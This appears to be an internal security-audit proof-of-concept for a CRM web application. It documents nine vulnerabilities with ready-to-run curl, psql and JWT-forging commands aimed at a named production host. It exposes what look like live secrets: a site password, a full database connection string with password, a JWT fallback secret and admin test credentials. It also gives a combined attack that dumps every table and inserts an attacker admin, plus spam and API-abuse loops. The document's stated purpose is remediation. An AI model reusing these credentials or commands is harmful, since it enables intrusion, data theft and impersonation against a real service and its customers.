# EDI CRM Security Issues - Proof of Concept
**WARNING:** These are active vulnerabilities. Use only for demonstration and testing purposes.

---

## 🔓 EXPLOIT #1: Hardcoded Site Password

**File:** `src/app/api/site-access/route.ts` (Line 3)  
**Also in:** `src/middleware.ts` (Line 6)

**Password:**
```
*Vb4h5bvMKJ#pWDZ2nTMS$km
```

**How to Exploit:**
1. Navigate to `https://edi-crm.com/site-access`
2. Enter password above
3. Cookie is set, full site access granted

**Demonstration:**
```bash
curl -X POST https://edi-crm.com/api/site-access \
  -H "Content-Type: application/json" \
  -d '{"password": "*Vb4h5bvMKJ#pWDZ2nTMS$km"}' \
  -c cookies.txt

# Now all requests with cookies.txt have site access
```

**Impact:** Complete bypass of site-wide authentication

---

## 🗄️ EXPLOIT #2: Database Credentials

**File:** `.env.production.local` (Lines 2-3)

**Credentials:**
```
Host: db.jpriyxeimjgckijdmazq.supabase.co
Port: 5432
Database: postgres
Username: postgres
Password: Q2P@c%RcQ%m33&L
```

**Connection String:**
```
postgresql://postgres:Q2P@c%RcQ%m33&L@db.jpriyxeimjgckijdmazq.supabase.co:5432/postgres
```

**How to Exploit:**
```bash
# Install PostgreSQL client
brew install postgresql  # Mac
apt-get install postgresql-client  # Linux

# Connect to database
psql "postgresql://postgres:Q2P@c%RcQ%m33&L@db.jpriyxeimjgckijdmazq.supabase.co:5432/postgres"

# Now run any SQL command:
SELECT * FROM "User";
SELECT * FROM "Customer";
UPDATE "User" SET role = 'ADMIN' WHERE email = 'attacker@example.com';
```

**Impact:** 
- Full database access
- Read all customer data
- Modify or delete any records
- Grant yourself admin access

---

## 🔑 EXPLOIT #3: JWT Secret Fallback

**File:** `src/lib/auth.ts` (Line 99)

**Hardcoded Secret:**
```typescript
secret: process.env.NEXTAUTH_SECRET || 'super-secret-key-that-is-at-least-32-characters-long-for-nextauth'
```

**How to Exploit:**
If `NEXTAUTH_SECRET` is not set (misconfiguration), anyone can forge JWT tokens.

```javascript
// Generate fake JWT token
const jwt = require('jsonwebtoken')

const payload = {
  sub: 'fake-user-id',
  name: 'Admin User',
  email: 'admin@example.com',
  role: 'ADMIN',
  iat: Math.floor(Date.now() / 1000),
  exp: Math.floor(Date.now() / 1000) + 86400
}

const token = jwt.sign(payload, 'super-secret-key-that-is-at-least-32-characters-long-for-nextauth')

console.log('Forged token:', token)
// Use this token in next-auth.session-token cookie
```

**Impact:** Impersonate any user, including ADMIN

---

## 🔓 EXPLOIT #4: User Enumeration (RBAC Bypass)

**File:** `src/app/api/users/route.ts`

**Vulnerability:** Missing role check - any authenticated user can list all users

**How to Exploit:**
1. Sign up as a CUSTOMER account
2. Login and get session token
3. Call `/api/users` endpoint

```bash
# 1. Login as customer
curl -X POST https://edi-crm.com/api/auth/callback/credentials \
  -H "Content-Type: application/json" \
  -d '{"email": "customer@example.com", "password": "mypassword"}' \
  -c cookies.txt

# 2. List all users (should require ADMIN, but doesn't)
curl https://edi-crm.com/api/users \
  -H "Cookie: $(cat cookies.txt)" \
  | jq

# Output: Full list of all users with emails and roles
# [
#   {"id": "...", "email": "admin@edi-crm.com", "role": "ADMIN"},
#   {"id": "...", "email": "tech@edi-crm.com", "role": "TECHNICIAN"},
#   ...
# ]
```

**Impact:**
- Email enumeration for phishing attacks
- Identify admin users for targeted attacks
- Privacy violation (GDPR/CCPA)

---

## 📍 EXPLOIT #5: Location Data Without Auth

**File:** `src/app/api/appointments/calculate-travel/route.ts`

**Vulnerability:** No authentication check - anyone can query customer/technician locations

**How to Exploit:**
```bash
# No authentication required!
curl -X POST https://edi-crm.com/api/appointments/calculate-travel \
  -H "Content-Type: application/json" \
  -d '{
    "technicianId": "tech-uuid-here",
    "customerId": "customer-uuid-here",
    "appointmentStartTime": "2026-02-15T09:00:00Z"
  }'

# Response contains:
# - Technician home address coordinates
# - Customer service address coordinates
# - Travel time between them
# - Distance
```

**Impact:** 
- Expose technician home addresses
- Expose customer business locations
- Privacy violation
- Stalking/harassment risk

---

## 🌐 EXPLOIT #6: Free Geocoding/Maps API Abuse

**Files:** 
- `src/app/api/maps/geocode/route.ts`
- `src/app/api/maps/travel-time/route.ts`

**Vulnerability:** No authentication - anyone can abuse Maps API at your expense

**How to Exploit:**
```bash
# Geocode any address (uses your API key)
curl "https://edi-crm.com/api/maps/geocode?address=1600+Amphitheatre+Parkway+Mountain+View+CA"

# Calculate travel time between any two points
curl "https://edi-crm.com/api/maps/travel-time?originLat=37.4224&originLng=-122.0842&destLat=37.7749&destLng=-122.4194"

# Script to spam API (costs you money):
for i in {1..10000}; do
  curl "https://edi-crm.com/api/maps/geocode?address=Address${i}" &
done
```

**Impact:**
- Unexpected API costs (Maps API charges per request)
- Resource exhaustion
- Service degradation for legitimate users

---

## ✉️ EXPLOIT #7: Spam Customer Creation

**File:** `src/app/api/contact/route.ts`

**Vulnerability:** No authentication or rate limiting

**How to Exploit:**
```bash
# Create spam customer records
for i in {1..1000}; do
  curl -X POST https://edi-crm.com/api/contact \
    -H "Content-Type: application/json" \
    -d "{
      \"firstName\": \"Spam${i}\",
      \"lastName\": \"User\",
      \"email\": \"spam${i}@example.com\",
      \"message\": \"Spam message\"
    }"
done

# This creates:
# - 1000 customer records
# - 1000 messages to all admin users
# - Database bloat
# - Admin inbox flood
```

**Impact:**
- Database pollution
- Admin message inbox flooded
- Resource exhaustion
- Difficult to identify legitimate contacts

---

## 🔐 EXPLOIT #8: Dev Mode Unlock

**File:** `src/app/api/dev-unlock/route.ts` (Line 5)

**Password (in comment):**
```
*Vb4h5bvMKJ#pWDZ2nTMS$km
```

**How to Exploit:**
```bash
curl -X POST https://edi-crm.com/api/dev-unlock \
  -H "Content-Type: application/json" \
  -d '{"password": "*Vb4h5bvMKJ#pWDZ2nTMS$km"}' \
  -c cookies.txt

# Dev mode now unlocked - may expose:
# - Test data seeding endpoint
# - Debug information
# - Additional admin features
```

**Impact:** Access to development features in production

---

## 🧪 EXPLOIT #9: Test User Credentials

**File:** `src/app/dev/page.tsx` (Lines 12-14)

**Credentials (if users exist in production):**
```
Email: admin@edi-crm.com
Password: test123
Role: ADMIN

Email: tech@edi-crm.com
Password: test123
Role: TECHNICIAN

Email: customer@edi-crm.com
Password: test123
Role: CUSTOMER
```

**How to Exploit:**
```bash
# Try to login with test credentials
curl -X POST https://edi-crm.com/api/auth/signin \
  -H "Content-Type: application/json" \
  -d '{"email": "admin@edi-crm.com", "password": "test123"}'

# If successful, you now have ADMIN access
```

**Impact:** 
- Full admin access if users exist
- Complete system compromise

---

## 📊 COMBINED ATTACK SCENARIO

**Scenario:** Attacker wants full database access

**Step 1:** Get database credentials
```bash
# Option A: Clone repository (if public or if attacker has access)
git clone https://github.com/yourorg/edi-crm
cat .env.production.local

# Option B: Check git history
git log --all --full-history -- "*.env*"
git show <commit-hash>:.env.production.local
```

**Step 2:** Connect to database
```bash
psql "postgresql://postgres:Q2P@c%RcQ%m33&L@db.jpriyxeimjgckijdmazq.supabase.co:5432/postgres"
```

**Step 3:** Extract data
```sql
-- Get all users
COPY (SELECT * FROM "User") TO STDOUT WITH CSV HEADER;

-- Get all customers
COPY (SELECT * FROM "Customer") TO STDOUT WITH CSV HEADER;

-- Get all appointments
COPY (SELECT * FROM "Appointment") TO STDOUT WITH CSV HEADER;

-- Get all invoices
COPY (SELECT * FROM "Invoice") TO STDOUT WITH CSV HEADER;
```

**Step 4:** Escalate privileges
```sql
-- Create new admin user
INSERT INTO "User" (id, email, password, name, role, "createdAt", "updatedAt")
VALUES (
  'attacker-id',
  'attacker@example.com',
  '$2a$10$...',  -- Bcrypt hash of known password
  'Attacker',
  'ADMIN',
  NOW(),
  NOW()
);
```

**Total Time:** < 5 minutes  
**Required Skills:** Basic command line, SQL knowledge  
**Required Tools:** curl, psql  
**Detection Difficulty:** Low (leaves audit trail in database logs)

---

## 🛡️ HOW TO VERIFY FIXES

After fixes are deployed, test that exploits no longer work:

### Test #1: Site Password Should Not Work
```bash
curl -X POST https://edi-crm.com/api/site-access \
  -H "Content-Type: application/json" \
  -d '{"password": "*Vb4h5bvMKJ#pWDZ2nTMS$km"}'

# Should return: 401 Unauthorized
```

### Test #2: Database Credentials Should Be Invalid
```bash
psql "postgresql://postgres:Q2P@c%RcQ%m33&L@db.jpriyxeimjgckijdmazq.supabase.co:5432/postgres"

# Should return: authentication failed
```

### Test #3: /api/users Should Require Admin
```bash
# Login as CUSTOMER
curl -X POST https://edi-crm.com/api/auth/callback/credentials \
  -d '{"email": "customer@test.com", "password": "password"}' \
  -c cookies.txt

# Try to list users
curl https://edi-crm.com/api/users -b cookies.txt

# Should return: 403 Forbidden
```

### Test #4: Location APIs Should Require Auth
```bash
curl -X POST https://edi-crm.com/api/appointments/calculate-travel \
  -H "Content-Type: application/json" \
  -d '{"technicianId": "x", "customerId": "y", "appointmentStartTime": "2026-02-15T09:00:00Z"}'

# Should return: 401 Unauthorized
```

### Test #5: Maps APIs Should Require Auth
```bash
curl "https://edi-crm.com/api/maps/geocode?address=test"

# Should return: 401 Unauthorized
```

---

## 🚨 IMPORTANT NOTES

1. **Do NOT test these exploits on production without authorization**
2. **These examples are for demonstration and fixing purposes only**
3. **After fixes are deployed, verify exploits no longer work**
4. **Document all testing in security audit log**
5. **If you discover additional vulnerabilities, document them immediately**

---

## 📝 DISCLOSURE TIMELINE

- **Feb 10, 2026:** Credentials committed to git (commit `955b65d`)
- **Feb 10, 2026:** Credentials removed from tracking (still in history)
- **Feb 14, 2026:** Security audit conducted
- **Feb 14, 2026:** Vulnerabilities documented
- **Feb 14, 2026:** Fixes recommended
- **[TBD]:** Fixes deployed
- **[TBD]:** External security audit scheduled

---

**This document is CONFIDENTIAL and should only be shared with authorized security personnel.**

**Purpose:** Educational and remediation only  
**Classification:** CONFIDENTIAL - Security Sensitive  
**Distribution:** Limited to security team and technical leads
